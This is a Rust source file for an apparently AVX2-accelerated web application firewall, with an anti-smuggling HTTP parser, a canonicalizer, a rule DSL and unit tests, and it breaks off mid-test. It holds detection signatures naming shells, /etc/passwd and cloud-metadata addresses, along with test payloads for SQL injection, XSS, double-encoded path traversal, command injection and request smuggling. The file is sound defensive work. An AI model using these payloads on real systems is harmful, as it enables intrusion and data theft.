//! AVX2-Accelerated Web Application Firewall (WAF) & Strict HTTP/1.1 Parser.
//!
//! Architecture:
//! 1. **Strict RFC 9112 Anti-Smuggling Parser (`parse_http_request`)**:
//!    - Uses `aegis_asm::find_crlf` (AVX2 32B/iter) to scan header boundaries.
//!    - Hard-rejects `CL.TE` / `TE.CL` smuggling, duplicate `Content-Length`,
//!      bare `\r`/`\n` CRLF injection, invalid methods/versions, and >16 KiB headers.
//! 2. **AVX2 Fast-Path Screen + Multi-Pass Canonicalizer**:
//!    - Uses `aegis_asm::waf_first_trigger` + `aegis_asm::ascii_tolower` to bypass
//!      expensive decoding on benign static traffic while still catching triggerless
//!      attacks (`../`, `169.254.169.254`, `union select`).
//!    - Performs up to 3 rounds of URL decoding (catching `%252e%252e`), HTML
//!      entity normalization, and SQL `/*comment*/` stripping.
//! 3. **OWASP-Class Rule Engine**:
//!    - Detects SQLi, XSS, Path Traversal/LFI, Command Injection, SSRF / Cloud
//!      Metadata access, and Log4Shell / SSTI payloads with rule IDs & severity.
//! 4. **Declarative Firewall Rule DSL (`CustomRule`)**:
//!    - Cloudflare-style boolean expressions with IPv4 CIDR matching:
//!      `http.path starts_with "/admin" and not ip.src in 127.0.0.0/8 -> block`.

#![forbid(unsafe_code)]

use std::net::{IpAddr, Ipv4Addr};
use std::sync::atomic::{AtomicU64, Ordering};

use aegis_asm::{ascii_tolower, find_crlf, waf_first_trigger};

pub const MAX_HEADER_BYTES: usize = 16 * 1024;
pub const MAX_HEADERS: usize = 64;
pub const MAX_BODY_BYTES: usize = 2 * 1024 * 1024;

// =========================================================================
// 1. Strict HTTP/1.1 Request Parser (Anti-Smuggling)
// =========================================================================

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct HttpRequest {
    pub method: String,
    pub raw_target: String,
    pub path: String,
    pub query: String,
    pub version: String,
    pub headers: Vec<(String, String)>, // lowercased header names
    pub body: Vec<u8>,
}

impl HttpRequest {
    pub fn header(&self, name: &str) -> Option<&str> {
        let low = name.to_ascii_lowercase();
        self.headers
            .iter()
            .find(|(k, _)| k == &low)
            .map(|(_, v)| v.as_str())
    }

    pub fn host(&self) -> Option<&str> {
        self.header("host")
    }

    pub fn user_agent(&self) -> Option<&str> {
        self.header("user-agent")
    }

    pub fn cookie(&self) -> Option<&str> {
        self.header("cookie")
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ParseError {
    Incomplete,
    HeaderTooLarge,
    TooManyHeaders,
    InvalidRequestLine,
    UnsupportedVersion,
    InvalidHeaderSyntax,
    BareCrOrLf,
    SmugglingClTeConflict,
    DuplicateContentLength,
    InvalidContentLength,
    MissingHostHeader,
    InvalidChunkedEncoding,
    BodyTooLarge,
}

impl std::fmt::Display for ParseError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{self:?}")
    }
}

/// Find `\r\n\r\n` header terminator using AVX2 `find_crlf`.
pub fn find_header_end(buf: &[u8]) -> Option<usize> {
    let mut off = 0usize;
    while off + 4 <= buf.len() {
        let rel = find_crlf(&buf[off..])?;
        let pos = off + rel;
        if pos + 3 < buf.len() && buf[pos + 2] == b'\r' && buf[pos + 3] == b'\n' {
            return Some(pos + 4);
        }
        off = pos + 2;
    }
    None
}

fn contains_bare_cr_or_lf(line: &[u8]) -> bool {
    line.iter().any(|&b| b == b'\r' || b == b'\n')
}

fn is_valid_method(m: &[u8]) -> bool {
    !m.is_empty()
        && m.len() <= 16
        && m.iter().all(|&b| b.is_ascii_uppercase())
}

fn decode_chunked(data: &[u8]) -> Result<(Vec<u8>, usize), ParseError> {
    let mut out = Vec::new();
    let mut pos = 0usize;
    loop {
        let rel = find_crlf(&data[pos..]).ok_or(ParseError::Incomplete)?;
        let size_line = &data[pos..pos + rel];
        if contains_bare_cr_or_lf(size_line) {
            return Err(ParseError::BareCrOrLf);
        }
        let size_str = std::str::from_utf8(size_line)
            .map_err(|_| ParseError::InvalidChunkedEncoding)?
            .split(';')
            .next()
            .unwrap_or("")
            .trim();
        let chunk_len = usize::from_str_radix(size_str, 16)
            .map_err(|_| ParseError::InvalidChunkedEncoding)?;
        pos += rel + 2;
        if chunk_len == 0 {
            // Trailing CRLF after 0-chunk
            if pos + 2 > data.len() {
                return Err(ParseError::Incomplete);
            }
            if &data[pos..pos + 2] != b"\r\n" {
                return Err(ParseError::InvalidChunkedEncoding);
            }
            pos += 2;
            return Ok((out, pos));
        }
        if out.len() + chunk_len > MAX_BODY_BYTES {
            return Err(ParseError::BodyTooLarge);
        }
        if pos + chunk_len + 2 > data.len() {
            return Err(ParseError::Incomplete);
        }
        out.extend_from_slice(&data[pos..pos + chunk_len]);
        pos += chunk_len;
        if &data[pos..pos + 2] != b"\r\n" {
            return Err(ParseError::InvalidChunkedEncoding);
        }
        pos += 2;
    }
}

/// Strictly parse an HTTP/1.x request from `buf`, returning `(request, bytes_consumed)`.
pub fn parse_http_request(buf: &[u8]) -> Result<(HttpRequest, usize), ParseError> {
    let Some(header_end) = find_header_end(buf) else {
        if buf.len() > MAX_HEADER_BYTES {
            return Err(ParseError::HeaderTooLarge);
        }
        return Err(ParseError::Incomplete);
    };
    if header_end > MAX_HEADER_BYTES {
        return Err(ParseError::HeaderTooLarge);
    }

    let head = &buf[..header_end - 4];
    let first_crlf = find_crlf(head).unwrap_or(head.len());
    let req_line = &head[..first_crlf];
    if contains_bare_cr_or_lf(req_line) {
        return Err(ParseError::BareCrOrLf);
    }
    let req_str = std::str::from_utf8(req_line).map_err(|_| ParseError::InvalidRequestLine)?;
    let mut parts = req_str.split(' ');
    let method = parts.next().ok_or(ParseError::InvalidRequestLine)?;
    let target = parts.next().ok_or(ParseError::InvalidRequestLine)?;
    let version = parts.next().ok_or(ParseError::InvalidRequestLine)?;
    if parts.next().is_some() || !is_valid_method(method.as_bytes()) || target.is_empty() {
        return Err(ParseError::InvalidRequestLine);
    }
    if version != "HTTP/1.1" && version != "HTTP/1.0" {
        return Err(ParseError::UnsupportedVersion);
    }

    let (path, query) = match target.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (target.to_string(), String::new()),
    };

    let mut headers = Vec::new();
    let mut content_length: Option<usize> = None;
    let mut has_transfer_encoding = false;
    let mut has_host = false;

    let mut off = if first_crlf + 2 <= head.len() {
        first_crlf + 2
    } else {
        head.len()
    };
    while off < head.len() {
        let rel = find_crlf(&head[off..]).unwrap_or(head.len() - off);
        let line = &head[off..off + rel];
        off = (off + rel + 2).min(head.len());
        if line.is_empty() {
            continue;
        }
        if contains_bare_cr_or_lf(line) {
            return Err(ParseError::BareCrOrLf);
        }
        if headers.len() >= MAX_HEADERS {
            return Err(ParseError::TooManyHeaders);
        }
        let colon = line
            .iter()
            .position(|&b| b == b':')
            .ok_or(ParseError::InvalidHeaderSyntax)?;
        if colon == 0 {
            return Err(ParseError::InvalidHeaderSyntax);
        }
        // RFC 9112 prohibits whitespace before colon in header field names
        if line[..colon].iter().any(|&b| b == b' ' || b == b'\t') {
            return Err(ParseError::InvalidHeaderSyntax);
        }
        let mut name_bytes = line[..colon].to_vec();
        ascii_tolower(&mut name_bytes);
        let name = String::from_utf8(name_bytes).map_err(|_| ParseError::InvalidHeaderSyntax)?;
        let val = std::str::from_utf8(&line[colon + 1..])
            .map_err(|_| ParseError::InvalidHeaderSyntax)?
            .trim()
            .to_string();

        if name == "content-length" {
            if content_length.is_some() {
                return Err(ParseError::DuplicateContentLength);
            }
            if !val.bytes().all(|b| b.is_ascii_digit()) || val.is_empty() {
                return Err(ParseError::InvalidContentLength);
            }
            let parsed: usize = val.parse().map_err(|_| ParseError::InvalidContentLength)?;
            if parsed > MAX_BODY_BYTES {
                return Err(ParseError::BodyTooLarge);
            }
            content_length = Some(parsed);
        } else if name == "transfer-encoding" {
            has_transfer_encoding = true;
        } else if name == "host" {
            has_host = true;
        }

        headers.push((name, val));
    }

    // Hard anti-smuggling rule: NEVER accept both Content-Length and Transfer-Encoding
    if content_length.is_some() && has_transfer_encoding {
        return Err(ParseError::SmugglingClTeConflict);
    }
    if version == "HTTP/1.1" && !has_host {
        return Err(ParseError::MissingHostHeader);
    }

    let (body, total_consumed) = if has_transfer_encoding {
        let (decoded, used) = decode_chunked(&buf[header_end..])?;
        (decoded, header_end + used)
    } else if let Some(cl) = content_length {
        if buf.len() < header_end + cl {
            return Err(ParseError::Incomplete);
        }
        (buf[header_end..header_end + cl].to_vec(), header_end + cl)
    } else {
        (Vec::new(), header_end)
    };

    Ok((
        HttpRequest {
            method: method.to_string(),
            raw_target: target.to_string(),
            path,
            query,
            version: version.to_string(),
            headers,
            body,
        },
        total_consumed,
    ))
}

// =========================================================================
// 2. Multi-Pass Canonicalizer + OWASP Rule Scanner
// =========================================================================

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn url_decode_once(input: &[u8]) -> (Vec<u8>, bool) {
    let mut out = Vec::with_capacity(input.len());
    let mut changed = false;
    let mut i = 0usize;
    while i < input.len() {
        if input[i] == b'%' && i + 2 < input.len() {
            if let (Some(h), Some(l)) = (hex_val(input[i + 1]), hex_val(input[i + 2])) {
                out.push((h << 4) | l);
                i += 3;
                changed = true;
                continue;
            }
        } else if input[i] == b'+' {
            out.push(b' ');
            i += 1;
            changed = true;
            continue;
        }
        out.push(input[i]);
        i += 1;
    }
    (out, changed)
}

fn collapse_spaces(s: &str) -> String {
    let mut collapsed = String::with_capacity(s.len());
    let mut prev_space = false;
    for ch in s.chars() {
        let is_sp = ch == ' ' || ch == '\t' || ch == '\r' || ch == '\n';
        if is_sp {
            if !prev_space {
                collapsed.push(' ');
            }
            prev_space = true;
        } else {
            collapsed.push(ch);
            prev_space = false;
        }
    }
    collapsed
}

fn strip_sql_comments(mut s: String, replacement: &str) -> String {
    while let Some(start) = s.find("/*") {
        if let Some(end_rel) = s[start + 2..].find("*/") {
            s.replace_range(start..start + 2 + end_rel + 2, replacement);
        } else {
            break;
        }
    }
    collapse_spaces(&s)
}

/// Multi-pass canonicalization (up to 3 rounds URL decoding + HTML entities +
/// SQL comment normalization + AVX2 ASCII lowercase).
/// Returns `(comment_elided_form, comment_spaced_form, saw_null)` so BOTH
/// `UN/**/ION SEL/**/ECT` and `1/**/UNION/**/SELECT` evasions are caught.
pub fn canonicalize_for_waf(raw: &[u8]) -> (String, String, bool) {
    let mut buf = raw.to_vec();
    let mut saw_null = buf.contains(&0);
    for _ in 0..3 {
        let (next, changed) = url_decode_once(&buf);
        if next.contains(&0) {
            saw_null = true;
        }
        buf = next;
        if !changed {
            break;
        }
    }
    ascii_tolower(&mut buf);
    let mut s = String::from_utf8_lossy(&buf).into_owned();
    // Common HTML entity obfuscations
    if s.contains('&') {
        s = s
            .replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&quot;", "\"")
            .replace("&#39;", "'")
            .replace("&#x27;", "'")
            .replace("&#60;", "<")
            .replace("&#x3c;", "<");
    }
    if s.contains("/*") {
        let elided = strip_sql_comments(s.clone(), "");
        let spaced = strip_sql_comments(s, " ");
        (elided, spaced, saw_null)
    } else {
        let c = collapse_spaces(&s);
        (c, String::new(), saw_null)
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WafCategory {
    SqlInjection,
    CrossSiteScripting,
    PathTraversal,
    CommandInjection,
    Ssrf,
    Log4ShellSsti,
    ProtocolSmuggling,
    CustomRule,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WafMatch {
    pub rule_id: String,
    pub category: WafCategory,
    pub score: u32,
    pub detail: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WafMode {
    Enforce,
    Monitor,
    Paranoid,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WafAction {
    Allow,
    LogOnly,
    Challenge,
    Block,
}

#[derive(Clone, Debug)]
pub struct WafVerdict {
    pub action: WafAction,
    pub total_score: u32,
    pub fast_path_bypassed: bool,
    pub matches: Vec<WafMatch>,
}

struct SignatureRule {
    id: &'static str,
    category: WafCategory,
    score: u32,
    pattern: &'static str,
}

const OWASP_RULES: &[SignatureRule] = &[
    // SQL Injection
    SignatureRule { id: "AEGIS-SQLI-001", category: WafCategory::SqlInjection, score: 60, pattern: "union select" },
    SignatureRule { id: "AEGIS-SQLI-002", category: WafCategory::SqlInjection, score: 60, pattern: "union all select" },
    SignatureRule { id: "AEGIS-SQLI-003", category: WafCategory::SqlInjection, score: 55, pattern: "' or '1'='1" },
    SignatureRule { id: "AEGIS-SQLI-004", category: WafCategory::SqlInjection, score: 55, pattern: "' or 1=1" },
    SignatureRule { id: "AEGIS-SQLI-005", category: WafCategory::SqlInjection, score: 50, pattern: " or 1=1" },
    SignatureRule { id: "AEGIS-SQLI-006", category: WafCategory::SqlInjection, score: 60, pattern: "drop table" },
    SignatureRule { id: "AEGIS-SQLI-007", category: WafCategory::SqlInjection, score: 50, pattern: "information_schema" },
    SignatureRule { id: "AEGIS-SQLI-008", category: WafCategory::SqlInjection, score: 50, pattern: "sleep(" },
    SignatureRule { id: "AEGIS-SQLI-009", category: WafCategory::SqlInjection, score: 50, pattern: "benchmark(" },
    SignatureRule { id: "AEGIS-SQLI-010", category: WafCategory::SqlInjection, score: 55, pattern: "waitfor delay" },
    SignatureRule { id: "AEGIS-SQLI-011", category: WafCategory::SqlInjection, score: 60, pattern: "xp_cmdshell" },
    SignatureRule { id: "AEGIS-SQLI-012", category: WafCategory::SqlInjection, score: 55, pattern: "';--" },
    // Cross-Site Scripting (XSS)
    SignatureRule { id: "AEGIS-XSS-001", category: WafCategory::CrossSiteScripting, score: 65, pattern: "<script" },
    SignatureRule { id: "AEGIS-XSS-002", category: WafCategory::CrossSiteScripting, score: 60, pattern: "javascript:" },
    SignatureRule { id: "AEGIS-XSS-003", category: WafCategory::CrossSiteScripting, score: 55, pattern: "onerror=" },
    SignatureRule { id: "AEGIS-XSS-004", category: WafCategory::CrossSiteScripting, score: 55, pattern: "onload=" },
    SignatureRule { id: "AEGIS-XSS-005", category: WafCategory::CrossSiteScripting, score: 55, pattern: "onmouseover=" },
    SignatureRule { id: "AEGIS-XSS-006", category: WafCategory::CrossSiteScripting, score: 60, pattern: "<iframe" },
    SignatureRule { id: "AEGIS-XSS-007", category: WafCategory::CrossSiteScripting, score: 55, pattern: "<svg" },
    SignatureRule { id: "AEGIS-XSS-008", category: WafCategory::CrossSiteScripting, score: 55, pattern: "document.cookie" },
    SignatureRule { id: "AEGIS-XSS-009", category: WafCategory::CrossSiteScripting, score: 50, pattern: "alert(" },
    // Path Traversal & LFI
    SignatureRule { id: "AEGIS-LFI-001", category: WafCategory::PathTraversal, score: 65, pattern: "../" },
    SignatureRule { id: "AEGIS-LFI-002", category: WafCategory::PathTraversal, score: 65, pattern: "..\\" },
    SignatureRule { id: "AEGIS-LFI-003", category: WafCategory::PathTraversal, score: 70, pattern: "/etc/passwd" },
    SignatureRule { id: "AEGIS-LFI-004", category: WafCategory::PathTraversal, score: 70, pattern: "/etc/shadow" },
    SignatureRule { id: "AEGIS-LFI-005", category: WafCategory::PathTraversal, score: 65, pattern: "/proc/self/environ" },
    SignatureRule { id: "AEGIS-LFI-006", category: WafCategory::PathTraversal, score: 65, pattern: "windows/win.ini" },
    // Command Injection
    SignatureRule { id: "AEGIS-CMDI-001", category: WafCategory::CommandInjection, score: 65, pattern: "; cat " },
    SignatureRule { id: "AEGIS-CMDI-002", category: WafCategory::CommandInjection, score: 65, pattern: "| sh" },
    SignatureRule { id: "AEGIS-CMDI-003", category: WafCategory::CommandInjection, score: 65, pattern: "/bin/sh" },
    SignatureRule { id: "AEGIS-CMDI-004", category: WafCategory::CommandInjection, score: 65, pattern: "/bin/bash" },
    SignatureRule { id: "AEGIS-CMDI-005", category: WafCategory::CommandInjection, score: 60, pattern: "$(" },
    SignatureRule { id: "AEGIS-CMDI-006", category: WafCategory::CommandInjection, score: 65, pattern: "&& whoami" },
    SignatureRule { id: "AEGIS-CMDI-007", category: WafCategory::CommandInjection, score: 65, pattern: "cmd.exe" },
    SignatureRule { id: "AEGIS-CMDI-008", category: WafCategory::CommandInjection, score: 65, pattern: "; id" },
    // SSRF & Cloud Metadata
    SignatureRule { id: "AEGIS-SSRF-001", category: WafCategory::Ssrf, score: 75, pattern: "169.254.169.254" },
    SignatureRule { id: "AEGIS-SSRF-002", category: WafCategory::Ssrf, score: 75, pattern: "metadata.google.internal" },
    SignatureRule { id: "AEGIS-SSRF-003", category: WafCategory::Ssrf, score: 75, pattern: "100.100.100.200" },
    SignatureRule { id: "AEGIS-SSRF-004", category: WafCategory::Ssrf, score: 65, pattern: "file://" },
    SignatureRule { id: "AEGIS-SSRF-005", category: WafCategory::Ssrf, score: 65, pattern: "gopher://" },
    SignatureRule { id: "AEGIS-SSRF-006", category: WafCategory::Ssrf, score: 65, pattern: "dict://" },
    // Log4Shell & SSTI
    SignatureRule { id: "AEGIS-JNDI-001", category: WafCategory::Log4ShellSsti, score: 85, pattern: "${jndi:" },
    SignatureRule { id: "AEGIS-JNDI-002", category: WafCategory::Log4ShellSsti, score: 70, pattern: "${env:" },
    SignatureRule { id: "AEGIS-JNDI-003", category: WafCategory::Log4ShellSsti, score: 70, pattern: "${lower:" },
    SignatureRule { id: "AEGIS-SSTI-001", category: WafCategory::Log4ShellSsti, score: 60, pattern: "{{" },
    SignatureRule { id: "AEGIS-SSTI-002", category: WafCategory::Log4ShellSsti, score: 55, pattern: "{%" },
];

// =========================================================================
// 3. Declarative Custom Firewall Rule DSL
// =========================================================================

#[derive(Clone, Debug)]
pub struct Ipv4Cidr {
    pub network: u32,
    pub mask: u32,
}

impl Ipv4Cidr {
    pub fn parse(s: &str) -> Result<Self, String> {
        let (ip_s, prefix_s) = s
            .split_once('/')
            .ok_or_else(|| format!("invalid CIDR '{s}'"))?;
        let ip: Ipv4Addr = ip_s.parse().map_err(|_| format!("invalid IPv4 '{ip_s}'"))?;
        let bits: u32 = prefix_s
            .parse()
            .map_err(|_| format!("invalid prefix '{prefix_s}'"))?;
        if bits > 32 {
            return Err("CIDR prefix > 32".into());
        }
        let mask = if bits == 0 { 0 } else { !0u32 << (32 - bits) };
        Ok(Self {
            network: u32::from(ip) & mask,
            mask,
        })
    }

    pub fn contains(&self, ip: IpAddr) -> bool {
        match ip {
            IpAddr::V4(v4) => (u32::from(v4) & self.mask) == self.network,
            IpAddr::V6(_) => false,
        }
    }
}

#[derive(Clone, Debug)]
pub enum ClauseOp {
    Eq(String),
    Neq(String),
    Contains(String),
    StartsWith(String),
    InCidr(Ipv4Cidr),
}

#[derive(Clone, Debug)]
pub struct Clause {
    pub negated: bool,
    pub field: String,
    pub op: ClauseOp,
}

#[derive(Clone, Debug)]
pub struct CustomRule {
    pub id: String,
    pub clauses: Vec<Clause>, // AND-ed together
    pub action: WafAction,
}

impl CustomRule {
    /// Parse a rule such as:
    /// `http.path starts_with "/admin" and not ip.src in 127.0.0.0/8 -> block`
    pub fn parse(id: &str, expr: &str) -> Result<Self, String> {
        let (cond_part, act_part) = expr
            .split_once("->")
            .ok_or_else(|| "missing '-> <action>'".to_string())?;
        let action = match act_part.trim().to_ascii_lowercase().as_str() {
            "block" => WafAction::Block,
            "challenge" => WafAction::Challenge,
            "allow" => WafAction::Allow,
            "log" => WafAction::LogOnly,
            other => return Err(format!("unknown action '{other}'")),
        };

        let mut clauses = Vec::new();
        for raw_clause in cond_part.split(" and ") {
            let mut s = raw_clause.trim();
            if s.is_empty() {
                continue;
            }
            let negated = if let Some(rest) = s.strip_prefix("not ") {
                s = rest.trim();
                true
            } else {
                false
            };
            let mut tokens = s.splitn(3, ' ');
            let field = tokens
                .next()
                .ok_or_else(|| "missing field".to_string())?
                .trim()
                .to_string();
            let op_str = tokens
                .next()
                .ok_or_else(|| "missing operator".to_string())?
                .trim();
            let raw_val = tokens
                .next()
                .ok_or_else(|| "missing operand".to_string())?
                .trim()
                .trim_matches('"')
                .to_string();

            let op = match op_str {
                "==" => ClauseOp::Eq(raw_val),
                "!=" => ClauseOp::Neq(raw_val),
                "contains" => ClauseOp::Contains(raw_val),
                "starts_with" => ClauseOp::StartsWith(raw_val),
                "in" => ClauseOp::InCidr(Ipv4Cidr::parse(&raw_val)?),
                other => return Err(format!("unknown operator '{other}'")),
            };
            clauses.push(Clause { negated, field, op });
        }
        if clauses.is_empty() {
            return Err("rule must contain at least one clause".into());
        }
        Ok(Self {
            id: id.to_string(),
            clauses,
            action,
        })
    }

    pub fn matches(&self, req: &HttpRequest, client_ip: IpAddr) -> bool {
        for c in &self.clauses {
            let hit = match &c.op {
                ClauseOp::InCidr(cidr) => {
                    if c.field == "ip.src" {
                        cidr.contains(client_ip)
                    } else {
                        false
                    }
                }
                other => {
                    let field_val = match c.field.as_str() {
                        "http.path" => req.path.as_str(),
                        "http.method" => req.method.as_str(),
                        "http.query" => req.query.as_str(),
                        "http.host" => req.host().unwrap_or(""),
                        "http.ua" => req.user_agent().unwrap_or(""),
                        f if f.starts_with("http.header.") => {
                            req.header(&f["http.header.".len()..]).unwrap_or("")
                        }
                        "ip.src" => "",
                        _ => "",
                    };
                    let ip_string;
                    let val = if c.field == "ip.src" {
                        ip_string = client_ip.to_string();
                        ip_string.as_str()
                    } else {
                        field_val
                    };
                    match other {
                        ClauseOp::Eq(v) => val == v,
                        ClauseOp::Neq(v) => val != v,
                        ClauseOp::Contains(v) => val.contains(v.as_str()),
                        ClauseOp::StartsWith(v) => val.starts_with(v.as_str()),
                        ClauseOp::InCidr(_) => unreachable!(),
                    }
                }
            };
            let effective = if c.negated { !hit } else { hit };
            if !effective {
                return false;
            }
        }
        true
    }
}

// =========================================================================
// 4. Unified WAF Engine
// =========================================================================

pub struct WafStatsSnapshot {
    pub inspected: u64,
    pub fast_path_clean: u64,
    pub blocked: u64,
    pub challenged: u64,
    pub monitored: u64,
}

pub struct WafEngine {
    mode: std::sync::RwLock<WafMode>,
    custom_rules: std::sync::RwLock<Vec<CustomRule>>,
    inspected: AtomicU64,
    fast_path_clean: AtomicU64,
    blocked: AtomicU64,
    challenged: AtomicU64,
    monitored: AtomicU64,
}

impl WafEngine {
    pub fn new(mode: WafMode) -> Self {
        Self {
            mode: std::sync::RwLock::new(mode),
            custom_rules: std::sync::RwLock::new(Vec::new()),
            inspected: AtomicU64::new(0),
            fast_path_clean: AtomicU64::new(0),
            blocked: AtomicU64::new(0),
            challenged: AtomicU64::new(0),
            monitored: AtomicU64::new(0),
        }
    }

    pub fn set_mode(&self, mode: WafMode) {
        *self.mode.write().unwrap() = mode;
    }

    pub fn mode(&self) -> WafMode {
        *self.mode.read().unwrap()
    }

    pub fn add_custom_rule(&self, rule: CustomRule) {
        self.custom_rules.write().unwrap().push(rule);
    }

    pub fn inspect(&self, req: &HttpRequest, client_ip: IpAddr) -> WafVerdict {
        self.inspected.fetch_add(1, Ordering::Relaxed);
        let mode = self.mode();

        // 1) Custom DSL rules first (can explicitly Allow, Challenge, or Block)
        {
            let rules = self.custom_rules.read().unwrap();
            for rule in rules.iter() {
                if rule.matches(req, client_ip) {
                    let effective_action = match (mode, rule.action) {
                        (WafMode::Monitor, WafAction::Block | WafAction::Challenge) => {
                            self.monitored.fetch_add(1, Ordering::Relaxed);
                            WafAction::LogOnly
                        }
                        (_, WafAction::Block) => {
                            self.blocked.fetch_add(1, Ordering::Relaxed);
                            WafAction::Block
                        }
                        (_, WafAction::Challenge) => {
                            self.challenged.fetch_add(1, Ordering::Relaxed);
                            WafAction::Challenge
                        }
                        (_, a) => a,
                    };
                    return WafVerdict {
                        action: effective_action,
                        total_score: if rule.action == WafAction::Block { 100 } else { 0 },
                        fast_path_bypassed: false,
                        matches: vec![WafMatch {
                            rule_id: rule.id.clone(),
                            category: WafCategory::CustomRule,
                            score: 100,
                            detail: format!("matched custom rule {}", rule.id),
                        }],
                    };
                }
            }
        }

        // 2) AVX2 Fast-Path Screen: if target, body, and inspected headers have
        //    ZERO AVX2 trigger bytes AND no ".." / metadata IP / SQL keywords,
        //    bypass deep multi-pass decoding immediately!
        let mut needs_deep_scan = waf_first_trigger(req.raw_target.as_bytes()).is_some()
            || (!req.body.is_empty() && waf_first_trigger(&req.body).is_some())
            || req.raw_target.contains("..")
            || req.raw_target.contains("169.254.169.254")
            || !req.query.is_empty()
            || !req.body.is_empty();

        if !needs_deep_scan {
            for (k, v) in &req.headers {
                if matches!(
                    k.as_str(),
                    "user-agent" | "referer" | "x-forwarded-for" | "x-api-key" | "cookie" | "host"
                ) && (waf_first_trigger(v.as_bytes()).is_some() || v.contains("169.254.169.254"))
                {
                    needs_deep_scan = true;
                    break;
                }
            }
        }

        if !needs_deep_scan {
            self.fast_path_clean.fetch_add(1, Ordering::Relaxed);
            return WafVerdict {
                action: WafAction::Allow,
                total_score: 0,
                fast_path_bypassed: true,
                matches: Vec::new(),
            };
        }

        // 3) Multi-pass canonicalization + OWASP signature evaluation across
        //    target, body, and high-risk headers.
        let mut matches = Vec::new();
        let mut total_score = 0u32;

        let mut scan_surface = |label: &str, raw: &[u8]| {
            if raw.is_empty() {
                return;
            }
            let (canon1, canon2, saw_null) = canonicalize_for_waf(raw);
            if saw_null {
                total_score += 75;
                matches.push(WafMatch {
                    rule_id: "AEGIS-NULL-001".to_string(),
                    category: WafCategory::PathTraversal,
                    score: 75,
                    detail: format!("null byte injection in {label}"),
                });
            }
            for rule in OWASP_RULES {
                if canon1.contains(rule.pattern) || (!canon2.is_empty() && canon2.contains(rule.pattern)) {
                    // Avoid duplicate firing of the same rule ID on one request
                    if !matches.iter().any(|m| m.rule_id == rule.id) {
                        total_score += rule.score;
                        matches.push(WafMatch {
                            rule_id: rule.id.to_string(),
                            category: rule.category,
                            score: rule.score,
                            detail: format!("matched '{}' in {label}", rule.pattern),
                        });
                    }
                }
            }
        };

        scan_surface("uri", req.raw_target.as_bytes());
        if !req.body.is_empty() {
            scan_surface("body", &req.body);
        }
        for (k, v) in &req.headers {
            if matches!(
                k.as_str(),
                "user-agent" | "referer" | "x-forwarded-for" | "cookie" | "host" | "x-custom-input"
            ) {
                scan_surface(k, v.as_bytes());
            }
        }

        let block_threshold = match mode {
            WafMode::Paranoid => 40,
            WafMode::Enforce | WafMode::Monitor => 50,
        };

        let action = if total_score >= block_threshold {
            match mode {
                WafMode::Monitor => {
                    self.monitored.fetch_add(1, Ordering::Relaxed);
                    WafAction::LogOnly
                }
                WafMode::Enforce | WafMode::Paranoid => {
                    self.blocked.fetch_add(1, Ordering::Relaxed);
                    WafAction::Block
                }
            }
        } else {
            WafAction::Allow
        };

        WafVerdict {
            action,
            total_score,
            fast_path_bypassed: false,
            matches,
        }
    }

    pub fn stats(&self) -> WafStatsSnapshot {
        WafStatsSnapshot {
            inspected: self.inspected.load(Ordering::Relaxed),
            fast_path_clean: self.fast_path_clean.load(Ordering::Relaxed),
            blocked: self.blocked.load(Ordering::Relaxed),
            challenged: self.challenged.load(Ordering::Relaxed),
            monitored: self.monitored.load(Ordering::Relaxed),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_req(raw: &[u8]) -> HttpRequest {
        parse_http_request(raw).expect("valid http").0
    }

    #[test]
    fn strict_parser_blocks_http_request_smuggling() {
        // CL.TE smuggling attempt
        let cl_te = b"POST / HTTP/1.1\r\nHost: edge.local\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG";
        assert_eq!(parse_http_request(cl_te).unwrap_err(), ParseError::SmugglingClTeConflict);

        // Duplicate Content-Length
        let dup_cl = b"POST / HTTP/1.1\r\nHost: edge.local\r\nContent-Length: 4\r\nContent-Length: 8\r\n\r\n12345678";
        assert_eq!(parse_http_request(dup_cl).unwrap_err(), ParseError::DuplicateContentLength);

        // Bare LF header injection
        let bare_lf = b"GET / HTTP/1.1\r\nHost: edge.local\nX-Injected: evil\r\n\r\n";
        assert_eq!(parse_http_request(bare_lf).unwrap_err(), ParseError::BareCrOrLf);

        // Space before colon
        let bad_hdr = b"GET / HTTP/1.1\r\nHost : edge.local\r\n\r\n";
        assert_eq!(parse_http_request(bad_hdr).unwrap_err(), ParseError::InvalidHeaderSyntax);

        // Valid chunked POST parses cleanly
        let chunked = b"POST /api/data HTTP/1.1\r\nHost: edge.local\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n";
        let (req, consumed) = parse_http_request(chunked).unwrap();
        assert_eq!(req.body, b"hello");
        assert_eq!(consumed, chunked.len());
    }

    #[test]
    fn waf_catches_all_owasp_vectors_including_double_encoding_and_comments() {
        let waf = WafEngine::new(WafMode::Enforce);
        let ip = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 42));

        let attacks: &[(&str, &[u8])] = &[
            ("sqli-comment-inline", b"GET /users?id=1%20UN/**/ION%20SEL/**/ECT%20password%20FROM%20users HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-comment-space", b"GET /users?id=1/**/UNION/**/SELECT/**/password HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("xss-html-ent", b"GET /search?q=%26lt%3Bscript%26gt%3Balert(1)%26lt%3B/script%26gt%3B HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("double-enc-lfi", b"GET /static/%252e%252e/%252e%252e/etc/passwd HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("cmdi", b"GET /ping?host=127.0.0.1%3B%20cat%20/etc/passwd HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
